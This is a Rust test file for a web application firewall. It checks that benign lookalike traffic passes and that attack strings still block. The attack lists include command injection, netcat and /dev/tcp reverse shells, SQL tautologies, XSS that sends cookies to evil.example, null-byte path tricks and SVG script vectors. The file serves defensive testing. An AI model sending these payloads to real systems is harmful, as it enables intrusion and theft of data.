//! Legitimate values that look like shell, SQL, script or file-path injection (GraphQL,
//! delimited lists and beacons, bot-manager sensor strings, stack traces, cookies, click
//! trackers' records, SVG icons), each beside the attacks the narrowed rules must still
//! block. The benign values are made up in the shape of recorded traffic (open-appsec
//! benchmark, development half); none is copied from it.

use pattern_guard_waf::Inspector;

const BLOCK: f64 = 7.0;

fn score(w: &Inspector, location: &str, v: &str) -> f64 {
    w.inspect_value(location, v, false).map_or(0.0, |f| f.score)
}

/// Command and SQL injection that every narrowing must keep blocking.
#[test]
fn shell_and_sql_attacks_still_block() {
    let w = Inspector::new();
    for attack in [
        ";id",
        "|id",
        // (`id` in backticks alone is Markdown's inline code: 4 before and after)
        "127.0.0.1`id`",
        ";`id`",
        "$(id)",
        "; ls -la",
        "&& cat /etc/passwd",
        "| nc -e /bin/sh 10.0.0.1 4444",
        "x;ls|nc 10.0.0.1 4444",
        "a|id|",
        "\"|id|\"",
        "127.0.0.1\nuname -a",
        "127.0.0.1\n/usr/bin/id",
        "127.0.0.1 | id",
        // a command line appended to the value a field holds, after a URL-encoded line
        // break, or alone after a separator
        "127.0.0.1%0aid",
        "127.0.0.1%0d%0awhoami",
        "127.0.0.1;pwd",
        "| sleep 5",
        "x;id;whoami;uname",
        "d=/dev&&(sh)0>$d/tcp/10.0.0.1/4444",
        "' or 1=1--",
        "1 or 1=1",
        "'||'1'='1",
        "1;select pg_sleep(5)",
    ] {
        let s = score(&w, "query:q", attack);
        assert!(s >= BLOCK, "{attack:?} scored {s}");
    }
}

/// PostgreSQL's `?` (has key) between a JSON document or path and a quoted key, and a
/// bot-manager sensor string whose fields are delimited by `"` (`"?"`, `";…`, `"#…`).
#[test]
fn json_has_key_operator_needs_json_on_its_left() {
    let w = Inspector::new();
    for attack in [
        "1 OR '{\"a\":\"b\"}' ? 'a'",
        "x' or data->'role' ? 'admin' --",
    ] {
        let s = score(&w, "query:q", attack);
        assert!(s >= BLOCK, "{attack:?} scored {s}");
    }
    let sensor =
        "7q]Vz\"T$]\"f*T\"dSKh#{Oc(2\"?\"7g\"<blS(G~]7|g\"#(1CdHN\"IP|}a5\";b Q\"x\"&\"\"?\"z";
    let s = score(&w, "json.sensor_data", sensor);
    assert!(s < BLOCK, "{sensor:?} scored {s}");
}

/// A number broken out of a numeric context needs a condition after `or` / `||`:
/// arithmetic between the fields of a pipe-delimited cookie is none.
#[test]
fn numeric_breakout_needs_a_condition_after_or() {
    let w = Inspector::new();
    for attack in [
        "1 or 1=1",
        "1||1=1",
        "-1 or 2>1",
        "1 || x<>0",
        "1 or sleep(5)",
    ] {
        let s = score(&w, "query:id", attack);
        assert!(s >= BLOCK, "{attack:?} scored {s}");
    }
    let seed = "-1234567890123456789||2024-10|1834-56|2034-12|1999-07";
    let s = score(&w, "cookie:seed", seed);
    assert!(s < BLOCK, "{seed:?} scored {s}");
}

/// A string broken out by an operator and a number must go on as SQL: a JavaScript
/// object literal in a consent cookie puts a string right after the number.
#[test]
fn string_breakout_needs_sql_after_the_operand() {
    let w = Inspector::new();
    for attack in [
        "x' = 1 or '1'='1",
        "x'+sleep(5)+'",
        "x'-1 or 1=1--",
        "'||'1'='1",
        "x' - 1;--",
    ] {
        let s = score(&w, "query:q", attack);
        assert!(s >= BLOCK, "{attack:?} scored {s}");
    }
    let consent = "{stamp:'-1',necessary:true,preferences:false,statistics:true,marketing:false,method:'explicit',ver:1,utc:1700000000000,region:'de'}";
    let s = score(&w, "cookie:consent", consent);
    assert!(s < BLOCK, "{consent:?} scored {s}");
}

/// A closed string, then `or` / `and` as a word (not `"order-…`, `'android-…`) and a
/// comparison, or arithmetic between literals or completed by the query's own quote: a
/// delimited beacon's `"||cart|…` or `"||-|…` fields are not SQL.
#[test]
fn quote_tautology_needs_whole_words_and_sql_operands() {
    let w = Inspector::new();
    for attack in [
        "' or 1=1",
        "' or ''='",
        "'or'1'='1",
        "'||'1'='1",
        "'&&1=1",
        "') or ('a'='a",
        "x' or name like '%",
        "' or 'x' is not null",
        // string arithmetic (MySQL reads `'' - ''` as 0, equal to any non-numeric string)
        "' or ''-'",
        "\" or \"\"*\"",
        "' and 1*1",
        "x'||'inj'||'",
        // the query's own closing quote completes the arithmetic
        "' or xyz-",
    ] {
        let s = score(&w, "query:q", attack);
        assert!(s >= BLOCK, "{attack:?} scored {s}");
    }
    for (location, v) in [
        (
            "query:context",
            "{\"action\":\"order-history\",\"params\":{}}",
        ),
        (
            "body:cd[JSON-LD]",
            "{\"@type\":\"ViewAction\",\"target\":\"android-app://com.example.shop/app/home\"}",
        ),
        ("json.selector", "div[class~=\"order-summary\"] > a > span"),
        ("query:products", "brand=l'oreal|cat=skin care|qty=1"),
        ("query:v5", "d=pagename \"||basket|mini basket\""),
        (
            "body",
            "step|loading of \"seat map\"||-|1700000000000|1700000000123|d",
        ),
        ("query:pld", "{\"trk\":\"|||id:0a1b2c3d4e5f\",\"n\":2}"),
        // punctuation between a sensor string's quotes is no literal of string arithmetic
        (
            "json.sensor_data",
            "3;0;1;7,2;\"k\"q.-x\"||\"{ab`c\"^u, x\"&&\"z",
        ),
        ("query:q", "he said \"yes\" and well-known"),
        ("query:q", "the \"red\" or blue-ish one"),
    ] {
        let s = score(&w, location, v);
        assert!(s < BLOCK, "{location} {v:?} scored {s}");
    }
}

/// `javascript:void(0);` as a JSON string or a quoted attribute (a click tracker records the
/// clicked button's link as `"destination":"javascript:void(0);"`) and `void('0')` run
/// nothing; script after the URI, or a quote that didn't open it, still blocks.
#[test]
fn void_script_uri_closed_by_its_own_quote_runs_nothing() {
    let w = Inspector::new();
    for attack in [
        "javascript:void(0);\"x\"",
        "javascript:void(0);'<b>x</b>'",
        "\"javascript:void(0);\"+import('//evil.example/x.js')+\"",
        "\"javascript:void(0);fetch('//evil.example/'+document.cookie)\"",
        "'javascript:void(0);\"'",
        "\"javascript:void(alert(1));\"",
        "\"javascript:void('x'+alert(1));\"",
        "\"javascript:void('\\\\');alert(1)//');\"",
        "{\"a\":\"javascript:void(0);\",\"b\":\"javascript:alert(1)\"}",
        "javascript:void('0');alert(1)",
    ] {
        let s = score(&w, "query:q", attack);
        assert!(s >= BLOCK, "{attack:?} scored {s}");
    }
    let button = |dest: &str| {
        format!(
            "{{\"classlist\":\"btn btn-primary add-to-cart\",\"destination\":\"{dest}\",\"id\":\"cart-btn\",\"imageurl\":\"\",\"innertext\":\"Add to cart\",\"numchildbuttons\":0,\"tag\":\"a\",\"type\":null,\"name\":\"\"}}"
        )
    };
    for (location, v) in [
        ("query:cd[buttonFeatures]", button("javascript:void(0);")),
        ("body:cd[buttonFeatures]", button("javascript:void(0); ")),
        ("query:cd[buttonFeatures]", button("javascript:void('0');")),
        ("query:oid", "javascript:void('0');".to_string()),
        ("query:oid", "javascript:void(\"\")".to_string()),
        (
            "json.links",
            "[\"javascript:void(0);\",\"/cart\",'javascript:void(0);']".to_string(),
        ),
    ] {
        let s = score(&w, location, &v);
        assert!(s < BLOCK, "{location} {v:?} scored {s}");
    }
}

/// A NUL in a JSON string counts where it cuts a file name or path short; binary data sent
/// as a JSON string and a bot-manager sensor string with a `%00` by chance are not paths.
/// Everywhere else a NUL counts as before.
#[test]
fn nul_in_json_counts_where_it_ends_a_path() {
    let w = Inspector::new();
    for (location, attack) in [
        ("json.file", "shell.php\0.jpg"),
        ("json.file", "shell.php%00.jpg"),
        ("json.avatar", "../../uploads/avatar.png\0"),
        ("json.template", "/var/www/html/index.php\0"),
        ("json.path", "c:\\inetpub\\wwwroot\\web.config\0.txt"),
        ("json.lang", "..\\..\\x\0"),
        ("json.include", "http://evil.example/x.txt?\0"),
        ("json[0].name", "report.pdf\0junk\0.png"),
        ("query:file", "abc\0def"),
        ("cookie:lang", "2;0;x\0"),
        ("body:name", "test\0"),
    ] {
        let s = score(&w, location, attack);
        assert!(s >= BLOCK, "{location} {attack:?} scored {s}");
    }
    for (location, v) in [
        (
            "json.sensor_data",
            "3;0;1;0;1234567;Qm9vbGVhbkZpZWxkcw0123456789AbCdEf=;9,17,0,1,2,56;t\"qx$\"d1\"%j=\"9p*t%hu?>w e4,q\"8j\"`c4r~r\"f%00dtv\"m*>\"@?||2",
        ),
        (
            "json.sensor_data",
            "2;0;3333333;4444444;8,20,0,0,1,0;y&l2$-!+!e,b m6i%00u%j%bz55(}q.c5#{b2v]gq&t1:c6",
        ),
        (
            "json.pvvf[0].vid",
            "[\"x^\u{8c}=\u{e}\u{80} \u{18}c\0\u{92}mz\"]",
        ),
        (
            "json[0].eventBody.header.guid",
            "\u{e8}t\u{2}m\u{80}\u{e6}@\0\u{83}\0",
        ),
        (
            "json.setup",
            "data:application/zip;base92,=/fc)f/6#`k=f}o%00t?b4gf0",
        ),
    ] {
        let s = score(&w, location, v);
        assert!(s < BLOCK, "{location} {v:?} scored {s}");
    }
}

/// A NUL after control characters is part of binary data (a gzip body read as a form
/// field's name, a cookie of raw bytes), not a path cut short; a NUL after text, a name or
/// a path still counts in every location.
#[test]
fn nul_in_binary_data_is_no_truncation() {
    let w = Inspector::new();
    for (location, attack) in [
        ("query:test", "test1%00"),
        ("query:op", "/etc/passwd%00"),
        ("cookie:lang", "../../../etc/passwd%00"),
        ("cookie:theme", "dark%00.css"),
        ("body:file", "shell.php%00.jpg"),
        ("param-name:test", "test\0"),
        ("query:x", "\u{e9}t\u{e9}%00"),
    ] {
        let s = score(&w, location, attack);
        assert!(s >= BLOCK, "{location} {attack:?} scored {s}");
    }
    for (location, v) in [
        (
            "body-name",
            "\u{1f}\u{8b}\u{8}\0\0\0\0\0\0\u{3}\u{ed}vms\u{f3}f",
        ),
        ("cookie:zsc", "%a3%03v%d1%a3%29x%2d%18%00w%9c%3b"),
        ("cookie:zsc", "s%ff%06%e2%1a%20%ad%18%00%c4"),
    ] {
        let s = score(&w, location, v);
        assert!(s < BLOCK, "{location} {v:?} scored {s}");
    }
}

/// An SVG of shapes alone (an icon in a data URI, a logo, an uploaded drawing) runs and
/// loads nothing; SVG that runs script, links, loads or animates, or sits beside another
/// dangerous tag, still blocks.
#[test]
fn svg_of_shapes_alone_is_no_dangerous_tag() {
    let w = Inspector::new();
    for attack in [
        "\"><svg onload=alert(1)>",
        "\"><svg/onload=alert(1)><path d=\"m0 0\"/></svg>",
        "\"><svg><script>alert(1)</script></svg>",
        "\"><svg><a xlink:href=\"javascript:alert(1)\"><text x=\"1\">x</text></a></svg>",
        "\"><svg><animate attributename=\"href\" values=\"javascript:alert(1)\"/></svg>",
        "\"><svg><set attributename=\"onmouseover\" to=\"alert(1)\"/></svg>",
        "\"><svg><use href=\"data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=#x\"/></svg>",
        "\"><svg><image href=\"//evil.example/x.png\"/></svg>",
        "\"><svg><path d=\"m0 0\" style=\"fill:url(//evil.example/p.svg#g)\"/></svg>",
        "\"><svg><path d=\"m0 0\"/></svg><iframe src=\"//evil.example/\"></iframe>",
        "\"><svg><foreignobject><iframe src=\"//evil.example/\"></iframe></foreignobject></svg>",
        "\"><svg><desc><![cdata[</desc><img src=x onerror=alert(1)>]]></desc></svg>",
        "\"><svg><g><rect width=\"9\" height=\"9\" onclick=\"alert(1)\"/></g></svg>",
        "\"><svg><rect width=\"9\" style=\"background:image-set('//evil.example/x' 1x)\"/></svg>",
        "\"><svg><rect width=\"9\" fill=\"\\75 rl(//evil.example/p.svg#g)\"/></svg>",
    ] {
        let s = score(&w, "query:q", attack);
        assert!(s >= BLOCK, "{attack:?} scored {s}");
    }
    let icon = "data:image/svg xml,<svg xmlns=\"http://www.w3.org/2000/svg\" viewBox=\"0 0 24 24\"><path fill=\"#333\" d=\"M12 2l3 7h7l-6 4 2 7-6-4-6 4 2-7-6-4h7z\"/></svg>";
    let button = format!(
        "{{\"classlist\":\"map-control\",\"destination\":\"\",\"id\":\"\",\"imageurl\":\"{}\",\"innertext\":\"\",\"numchildbuttons\":0,\"tag\":\"button\",\"type\":\"button\",\"name\":\"\",\"value\":\"\"}}",
        icon.replace('"', "\\\"")
    );
    for (location, v) in [
        ("query:cd[buttonFeatures]", button.as_str()),
        (
            "json.req[0].md.md[3].tagData.logo",
            "data:image/svg+xml,<svg xmlns=\"http://www.w3.org/2000/svg\" role=\"img\" viewBox=\"0 0 200 80\"><path fill=\"#123456\" d=\"M10 10h50v20h-50z\"/><text x=\"70\" y=\"40\" font-size=\"20\">Shop</text></svg>",
        ),
        (
            "path",
            "/css/vendor/data:image/svg+xml;utf8,<svg xmlns=\"http://www.w3.org/2000/svg\" version=\"1.1\" width=\"16\" height=\"12\" viewBox=\"0 0 16 12\"><polygon points=\"0,0 16,0 8,12\" style=\"fill:rgb(40,40,40)\"></polygon></svg>",
        ),
        (
            "json.resources[3].n",
            "data:image/svg+xml;utf8,<svg version='1.1' xmlns='http://www.w3.org/2000/svg' xmlns:xlink='http://www.w3.org/1999/xlink' width='40px' height='20px' viewBox='0 0 40 20' focusable='false'><defs><clipPath id='c'><rect width='40' height='20'/></clipPath></defs><line clip-path='url(#c)' fill='none' stroke='#000' x1='40' y1='0' x2='0' y2='20' style='stroke:rgb(200,200,200); stroke-width:2' /></svg>",
        ),
        (
            "body:file",
            "<svg xmlns=\"http://www.w3.org/2000/svg\" viewBox=\"0 0 100 100\"> <path d=\"M30,1h40l29,29v40l-29,29h-40l-29-29v-40z\" stroke=\"#000\" fill=\"none\"/> <text x=\"50\" y=\"68\" font-size=\"48\" fill=\"#fff\" text-anchor=\"middle\"><![CDATA[404]]></text> </svg>",
        ),
        // base64 of an SVG of a framed square with a non-scaling stroke
        (
            "json.variables.cartItems[0].configuration.outline",
            "PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciIHZpZXdCb3g9IjAgMCAxMDAgMTAwIj4KICA8ZyB0cmFuc2Zvcm09InRyYW5zbGF0ZSg1MCA1MCkiPgogICAgPHJlY3QgeD0iLTQwIiB5PSItNDAiIHdpZHRoPSI4MCIgaGVpZ2h0PSI4MCIgc3R5bGU9ImZpbGw6IG5vbmU7IHN0cm9rZTogYmx1ZTsgc3Ryb2tlLXdpZHRoOiAxOyB2ZWN0b3ItZWZmZWN0OiBub24tc2NhbGluZy1zdHJva2U7Ii8+CiAgPC9nPgo8L3N2Zz4=",
        ),
    ] {
        let s = score(&w, location, v);
        assert!(s < BLOCK, "{location} {v:?} scored {s}");
    }
}

/// GraphQL queries, delimited lists, beacons and stack traces.
#[test]
fn shell_lookalikes_stay_below_block() {
    let w = Inspector::new();
    for (location, v) in [
        (
            "json.query",
            "query Order($id: ID!) {\n  order(id: $id) {\n    id\n    date\n    node {\n      id\n      time\n      zip\n    }\n  }\n}",
        ),
        ("json.query", "{\n  viewer {\n    id\n    login\n  }\n}"),
        ("body:c9", "color|cat|size"),
        ("body:fields", "name\nid"),
        ("json.label", "& More"),
        ("cookie:pv", "shop.example|cc|tabs|cart"),
        (
            "body",
            "$a=1|1|_load_|-|1700000000000|fetch|9|rm|x|svn|2|fetch|_load_|cat|7",
        ),
        (
            "json.stack",
            "TypeError: a is undefined\n    at render (<anonymous>:12:34)\n    at <inline>:485:17374\n    at w (app.js:1:200)",
        ),
        (
            "json.sensor_data",
            "k3;w&q9|ab x7;df@z|nl{;pr 5&ul|q,a]r:n/as -x|w.5 3|sh9 ;",
        ),
    ] {
        let s = score(&w, location, v);
        assert!(s < BLOCK, "{location} {v:?} scored {s}");
    }
}
